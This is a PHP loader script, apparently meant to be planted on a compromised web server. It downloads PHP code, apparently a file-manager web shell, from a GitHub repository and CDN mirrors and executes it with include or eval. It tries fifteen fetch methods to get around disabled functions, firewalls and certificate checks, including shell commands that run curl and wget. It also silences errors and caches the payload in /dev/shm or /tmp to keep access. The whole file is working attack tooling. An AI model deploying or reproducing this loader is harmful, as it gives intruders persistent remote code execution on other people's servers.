<?php
/**
 * ABADI NAN JAYA - Ultimate Loader
 * Bypass: allow_url_fopen=Off, curl disabled, firewall, WAF, SSL issues
 * Level tertinggi - 15+ fetch methods
 */
@error_reporting(0);
@ini_set('display_errors','0');
@ini_set('log_errors','0');
@ini_set('allow_url_fopen','1');
@ini_set('default_socket_timeout','60');
if(function_exists('set_time_limit'))@set_time_limit(300);
@ini_set('max_execution_time','300');
@ini_set('memory_limit','512M');

while(@ob_get_level())@ob_end_clean();
@ob_start();

if(!headers_sent()){
    @header('Content-Type:text/html;charset=UTF-8');
    @header('Cache-Control:no-store,no-cache,must-revalidate,max-age=0');
    @header('Pragma:no-cache');
    @header('X-LiteSpeed-Cache-Control:no-cache,no-store,must-revalidate');
    @header('X-Accel-Expires:0');
    @header('CF-Cache-Status:BYPASS');
}

// URL target - raw GitHub
$_URLS = array(
    'https://raw.githubusercontent.com/BlackNovaHub/AbadiNanJaya/main/index.php',
    'https://raw.githubusercontent.com/BlackNovaHub/AbadiNanJaya/refs/heads/main/index.php',
    'https://cdn.jsdelivr.net/gh/BlackNovaHub/AbadiNanJaya@main/index.php',
    'https://rawcdn.githack.com/BlackNovaHub/AbadiNanJaya/main/index.php',
);
$_TTL = 300;
$_DEBUG = isset($_GET['debug']);

// Cache di luar webroot
function _cdir(){
    $ds = array('/dev/shm/abadi_ult','/tmp/abadi_ult');
    if(function_exists('sys_get_temp_dir')){
        $t = @sys_get_temp_dir();
        if($t) $ds[] = rtrim($t,'/\\').'/abadi_ult';
    }
    foreach($ds as $d){
        if(!is_dir($d))@mkdir($d,0700,true);
        if(is_dir($d)&&is_writable($d))return $d;
    }
    return '';
}

function _cfile(){
    $d = _cdir();
    if(!$d)return '';
    $h = isset($_SERVER['HTTP_HOST'])?$_SERVER['HTTP_HOST']:'x';
    return $d.'/u_'.substr(md5(__FILE__.'|'.$h),0,12).'.php';
}

// Check function available
function _fn($n){
    if(!function_exists($n))return false;
    $d = @ini_get('disable_functions');
    if(!$d)return true;
    return stripos($d,$n)===false;
}

// User-Agent rotation
function _ua(){
    $l = array(
        'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
        'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
        'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
        'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:121.0) Gecko/20100101 Firefox/121.0',
    );
    return $l[array_rand($l)];
}

// Validate response
function _ok($b){
    if(!is_string($b)||strlen($b)<1000)return false;
    if(strpos($b,'<?php')===false&&strpos($b,'<?')===false)return false;
    if(stripos($b,'ABADI')===false&&stripos($b,'FM_')===false)return false;
    return true;
}

// SSL context untuk semua stream
function _sslctx(){
    return array(
        'ssl'=>array(
            'verify_peer'=>false,
            'verify_peer_name'=>false,
            'allow_self_signed'=>true,
            'verify_depth'=>0,
            'cafile'=>false,
            'capath'=>false,
        )
    );
}

// HTTP headers
function _hdrs($ua){
    return "User-Agent: $ua\r\n".
           "Accept: text/html,application/xhtml+xml,*/*;q=0.8\r\n".
           "Accept-Language: en-US,en;q=0.9,id;q=0.8\r\n".
           "Accept-Encoding: identity\r\n".
           "Cache-Control: no-cache\r\n".
           "Pragma: no-cache\r\n".
           "Connection: close\r\n";
}

// MEGA FETCH - 15+ methods
function _fetch($urls){
    global $_DEBUG;
    $ua = _ua();
    $hdr = _hdrs($ua);
    $tried = array();
    $errors = array();

    foreach($urls as $url){
        $p = @parse_url($url);
        if(!$p)continue;
        $host = $p['host'];
        $path = isset($p['path'])?$p['path']:'/';
        $ssl = (isset($p['scheme'])&&$p['scheme']==='https');
        $port = isset($p['port'])?(int)$p['port']:($ssl?443:80);

        // === METHOD 1: cURL (paling reliable) ===
        if(_fn('curl_init')&&_fn('curl_exec')&&_fn('curl_setopt')){
            $tried[]='curl:'.$host;
            $ch = @curl_init();
            if($ch){
                @curl_setopt($ch,CURLOPT_URL,$url);
                @curl_setopt($ch,CURLOPT_RETURNTRANSFER,true);
                @curl_setopt($ch,CURLOPT_FOLLOWLOCATION,true);
                @curl_setopt($ch,CURLOPT_MAXREDIRS,10);
                @curl_setopt($ch,CURLOPT_TIMEOUT,60);
                @curl_setopt($ch,CURLOPT_CONNECTTIMEOUT,30);
                @curl_setopt($ch,CURLOPT_SSL_VERIFYPEER,false);
                @curl_setopt($ch,CURLOPT_SSL_VERIFYHOST,0);
                @curl_setopt($ch,CURLOPT_USERAGENT,$ua);
                @curl_setopt($ch,CURLOPT_ENCODING,'');
                @curl_setopt($ch,CURLOPT_HTTPHEADER,array(
                    'Accept: text/html,*/*;q=0.8',
                    'Accept-Language: en-US,en;q=0.9',
                    'Cache-Control: no-cache',
                ));
                // Try without proxy first
                @curl_setopt($ch,CURLOPT_PROXY,'');
                @curl_setopt($ch,CURLOPT_HTTPPROXYTUNNEL,false);
                // DNS cache bypass
                @curl_setopt($ch,CURLOPT_DNS_CACHE_TIMEOUT,0);
                @curl_setopt($ch,CURLOPT_FRESH_CONNECT,true);
                // IPv4 only (sometimes IPv6 fails)
                if(defined('CURLOPT_IPRESOLVE'))@curl_setopt($ch,CURLOPT_IPRESOLVE,CURL_IPRESOLVE_V4);

                $b = @curl_exec($ch);
                $err = @curl_error($ch);
                $code = @curl_getinfo($ch,CURLINFO_HTTP_CODE);
                @curl_close($ch);

                if(_ok($b))return array(true,$b,'curl:'.$host,$tried);
                if($err)$errors[]="curl:$err";
            }
        }

        // === METHOD 2: file_get_contents dengan context ===
        if(_fn('file_get_contents')){
            $tried[]='fgc:'.$host;
            $ctx = @stream_context_create(array_merge(_sslctx(),array(
                'http'=>array(
                    'method'=>'GET',
                    'header'=>$hdr,
                    'timeout'=>60,
                    'ignore_errors'=>true,
                    'follow_location'=>1,
                    'max_redirects'=>10,
                    'protocol_version'=>1.1,
                )
            )));
            $b = @file_get_contents($url,false,$ctx);
            if(_ok($b))return array(true,$b,'fgc:'.$host,$tried);
        }

        // === METHOD 3: fopen + stream_get_contents ===
        if(_fn('fopen')&&_fn('stream_get_contents')){
            $tried[]='fopen:'.$host;
            $ctx = @stream_context_create(array_merge(_sslctx(),array(
                'http'=>array('header'=>$hdr,'timeout'=>60,'ignore_errors'=>true)
            )));
            $fp = @fopen($url,'rb',false,$ctx);
            if($fp){
                $b = @stream_get_contents($fp);
                @fclose($fp);
                if(_ok($b))return array(true,$b,'fopen:'.$host,$tried);
            }
        }

        // === METHOD 4: file() array ===
        if(_fn('file')){
            $tried[]='file:'.$host;
            $ctx = @stream_context_create(array_merge(_sslctx(),array(
                'http'=>array('header'=>$hdr,'timeout'=>60)
            )));
            $lines = @file($url,FILE_IGNORE_NEW_LINES,$ctx);
            if(is_array($lines)){
                $b = implode("\n",$lines);
                if(_ok($b))return array(true,$b,'file:'.$host,$tried);
            }
        }

        // === METHOD 5: readfile ke output buffer ===
        if(_fn('readfile')){
            $tried[]='readfile:'.$host;
            $ctx = @stream_context_create(array_merge(_sslctx(),array(
                'http'=>array('header'=>$hdr,'timeout'=>60)
            )));
            @ob_start();
            $ok = @readfile($url,false,$ctx);
            $b = @ob_get_clean();
            if($ok!==false&&_ok($b))return array(true,$b,'readfile:'.$host,$tried);
        }

        // === METHOD 6: copy ke temp lalu baca ===
        if(_fn('copy')&&_fn('file_get_contents')){
            $tried[]='copy:'.$host;
            $tmp = _cdir();
            if($tmp){
                $tf = $tmp.'/fetch_'.mt_rand(1000,9999).'.tmp';
                $ctx = @stream_context_create(array_merge(_sslctx(),array(
                    'http'=>array('header'=>$hdr,'timeout'=>60)
                )));
                if(@copy($url,$tf,$ctx)&&is_file($tf)){
                    $b = @file_get_contents($tf);
                    @unlink($tf);
                    if(_ok($b))return array(true,$b,'copy:'.$host,$tried);
                }
                @unlink($tf);
            }
        }

        // === METHOD 7: stream_socket_client (raw HTTPS) ===
        if(_fn('stream_socket_client')&&_fn('fwrite')&&_fn('stream_get_contents')){
            $tried[]='stream_socket:'.$host;
            $target = ($ssl?'ssl://':'').$host.':'.$port;
            $ctx = @stream_context_create(_sslctx());
            $fp = @stream_socket_client($target,$errno,$errstr,30,STREAM_CLIENT_CONNECT,$ctx);
            if($fp){
                @stream_set_timeout($fp,60);
                $req = "GET $path HTTP/1.1\r\nHost: $host\r\n$hdr\r\n";
                @fwrite($fp,$req);
                $raw = @stream_get_contents($fp);
                @fclose($fp);
                // Parse HTTP response
                $pos = strpos($raw,"\r\n\r\n");
                if($pos!==false){
                    $b = substr($raw,$pos+4);
                    // Handle chunked encoding
                    if(stripos(substr($raw,0,$pos),'Transfer-Encoding: chunked')!==false){
                        $b = _unchunk($b);
                    }
                    if(_ok($b))return array(true,$b,'stream_socket:'.$host,$tried);
                }
            }else{
                $errors[]="stream_socket:$errstr";
            }
        }

        // === METHOD 8: fsockopen (legacy) ===
        if(_fn('fsockopen')&&_fn('fwrite')&&_fn('fread')){
            $tried[]='fsockopen:'.$host;
            $fp = @fsockopen(($ssl?'ssl://':'').$host,$port,$errno,$errstr,30);
            if($fp){
                @stream_set_timeout($fp,60);
                $req = "GET $path HTTP/1.0\r\nHost: $host\r\n$hdr\r\n";
                @fwrite($fp,$req);
                $raw = '';
                while(!feof($fp)){
                    $chunk = @fread($fp,8192);
                    if($chunk===false)break;
                    $raw .= $chunk;
                }
                @fclose($fp);
                $pos = strpos($raw,"\r\n\r\n");
                if($pos!==false){
                    $b = substr($raw,$pos+4);
                    if(_ok($b))return array(true,$b,'fsockopen:'.$host,$tried);
                }
            }else{
                $errors[]="fsockopen:$errstr";
            }
        }

        // === METHOD 9: pfsockopen (persistent) ===
        if(_fn('pfsockopen')&&_fn('fwrite')&&_fn('fread')){
            $tried[]='pfsockopen:'.$host;
            $fp = @pfsockopen(($ssl?'ssl://':'').$host,$port,$errno,$errstr,30);
            if($fp){
                @stream_set_timeout($fp,60);
                $req = "GET $path HTTP/1.0\r\nHost: $host\r\n$hdr\r\n";
                @fwrite($fp,$req);
                $raw = '';
                while(!feof($fp)){
                    $chunk = @fread($fp,8192);
                    if($chunk===false)break;
                    $raw .= $chunk;
                }
                @fclose($fp);
                $pos = strpos($raw,"\r\n\r\n");
                if($pos!==false){
                    $b = substr($raw,$pos+4);
                    if(_ok($b))return array(true,$b,'pfsockopen:'.$host,$tried);
                }
            }
        }

        // === METHOD 10: socket_create (raw socket) ===
        if(_fn('socket_create')&&_fn('socket_connect')&&_fn('socket_write')&&_fn('socket_read')&&!$ssl){
            $tried[]='socket:'.$host;
            $ip = @gethostbyname($host);
            if($ip&&$ip!==$host){
                $sock = @socket_create(AF_INET,SOCK_STREAM,SOL_TCP);
                if($sock){
                    @socket_set_option($sock,SOL_SOCKET,SO_RCVTIMEO,array('sec'=>60,'usec'=>0));
                    @socket_set_option($sock,SOL_SOCKET,SO_SNDTIMEO,array('sec'=>30,'usec'=>0));
                    if(@socket_connect($sock,$ip,$port)){
                        $req = "GET $path HTTP/1.0\r\nHost: $host\r\n$hdr\r\n";
                        @socket_write($sock,$req);
                        $raw = '';
                        while(($chunk=@socket_read($sock,8192))!==false&&$chunk!==''){
                            $raw .= $chunk;
                        }
                        @socket_close($sock);
                        $pos = strpos($raw,"\r\n\r\n");
                        if($pos!==false){
                            $b = substr($raw,$pos+4);
                            if(_ok($b))return array(true,$b,'socket:'.$host,$tried);
                        }
                    }
                    @socket_close($sock);
                }
            }
        }

        // === METHOD 11: shell_exec curl ===
        if(_fn('shell_exec')){
            $tried[]='shell_curl:'.$host;
            $cmd = 'curl -sL -k --max-time 60 -A '.escapeshellarg($ua).' '.escapeshellarg($url).' 2>/dev/null';
            $b = @shell_exec($cmd);
            if(_ok($b))return array(true,$b,'shell_curl:'.$host,$tried);
        }

        // === METHOD 12: shell_exec wget ===
        if(_fn('shell_exec')){
            $tried[]='shell_wget:'.$host;
            $cmd = 'wget -qO- --timeout=60 --no-check-certificate --user-agent='.escapeshellarg($ua).' '.escapeshellarg($url).' 2>/dev/null';
            $b = @shell_exec($cmd);
            if(_ok($b))return array(true,$b,'shell_wget:'.$host,$tried);
        }

        // === METHOD 13: exec curl ===
        if(_fn('exec')){
            $tried[]='exec_curl:'.$host;
            $out = array();
            $cmd = 'curl -sL -k --max-time 60 -A '.escapeshellarg($ua).' '.escapeshellarg($url).' 2>/dev/null';
            @exec($cmd,$out,$ret);
            if($ret===0&&is_array($out)){
                $b = implode("\n",$out);
                if(_ok($b))return array(true,$b,'exec_curl:'.$host,$tried);
            }
        }

        // === METHOD 14: passthru ke buffer ===
        if(_fn('passthru')){
            $tried[]='passthru:'.$host;
            $cmd = 'curl -sL -k --max-time 60 '.escapeshellarg($url).' 2>/dev/null';
            @ob_start();
            @passthru($cmd);
            $b = @ob_get_clean();
            if(_ok($b))return array(true,$b,'passthru:'.$host,$tried);
        }

        // === METHOD 15: proc_open ===
        if(_fn('proc_open')&&_fn('stream_get_contents')){
            $tried[]='proc_open:'.$host;
            $desc = array(0=>array('pipe','r'),1=>array('pipe','w'),2=>array('pipe','w'));
            $cmd = 'curl -sL -k --max-time 60 '.escapeshellarg($url);
            $proc = @proc_open($cmd,$desc,$pipes);
            if(is_resource($proc)){
                @fclose($pipes[0]);
                $b = @stream_get_contents($pipes[1]);
                @fclose($pipes[1]);
                @fclose($pipes[2]);
                @proc_close($proc);
                if(_ok($b))return array(true,$b,'proc_open:'.$host,$tried);
            }
        }
    }

    // Debug info
    if($_DEBUG){
        header('X-Abadi-Tried: '.implode(',',$tried));
        header('X-Abadi-Errors: '.implode('; ',$errors));
    }

    return array(false,'',$errors,$tried);
}

// Unchunk HTTP response
function _unchunk($str){
    $out = '';
    while($str!==''){
        $p = strpos($str,"\r\n");
        if($p===false)break;
        $n = hexdec(trim(substr($str,0,$p)));
        if($n<=0)break;
        $out .= substr($str,$p+2,$n);
        $str = substr($str,$p+2+$n+2);
    }
    return $out;
}

// Prepare source
function _prep($s){
    $s = (string)$s;
    if(substr($s,0,3)==="\xEF\xBB\xBF")$s=substr($s,3);
    $s = preg_replace('/^\s*<\?php\s*/i','',$s,1);
    $s = preg_replace('/^\s*<\?\s*/i','',$s,1);
    return $s;
}

// Execute code
function _run($s){
    $code = _prep($s);
    $cache = _cfile();

    // Try cache file
    if($cache&&_fn('file_put_contents')){
        if(@file_put_contents($cache,"<?php\n".$code)!==false){
            @chmod($cache,0600);
            @include($cache);
            return true;
        }
    }

    // Try temp file
    if(_fn('file_put_contents')){
        $dir = _cdir();
        if(!$dir&&function_exists('sys_get_temp_dir'))$dir=@sys_get_temp_dir();
        if($dir){
            $tf = rtrim($dir,'/\\').'/abadi_'.mt_rand(100000,999999).'.php';
            if(@file_put_contents($tf,"<?php\n".$code)!==false){
                @include($tf);
                @unlink($tf);
                return true;
            }
        }
    }

    // Try eval
    if(_fn('eval')){
        @eval($code);
        return true;
    }

    // Try create_function (PHP < 8)
    if(_fn('create_function')&&PHP_VERSION_ID<80000){
        $fn = @create_function('',$code);
        if($fn){$fn();return true;}
    }

    return false;
}

// === MAIN ===
$force = isset($_GET['refresh'])||isset($_GET['nocache'])||isset($_GET['r']);
$cacheFile = _cfile();

// Try cache first
if(!$force&&$_TTL>0&&$cacheFile&&is_file($cacheFile)){
    $age = time()-(int)@filemtime($cacheFile);
    if($age>=0&&$age<$_TTL){
        @include($cacheFile);
        exit;
    }
}

// Fetch
list($ok,$body,$via,$tried) = _fetch($_URLS);

// Debug headers
if($_DEBUG&&!headers_sent()){
    @header('X-Abadi-OK: '.($ok?'1':'0'));
    @header('X-Abadi-Via: '.(is_string($via)?$via:implode(',',$via)));
    @header('X-Abadi-Tried: '.implode(',',$tried));
    @header('X-Abadi-Len: '.strlen($body));
}

// If fetch failed, try cache
if(!$ok||!_ok($body)){
    if($cacheFile&&is_file($cacheFile)){
        @include($cacheFile);
        exit;
    }
    // Silent exit
    exit;
}

// Execute
@_run($body);
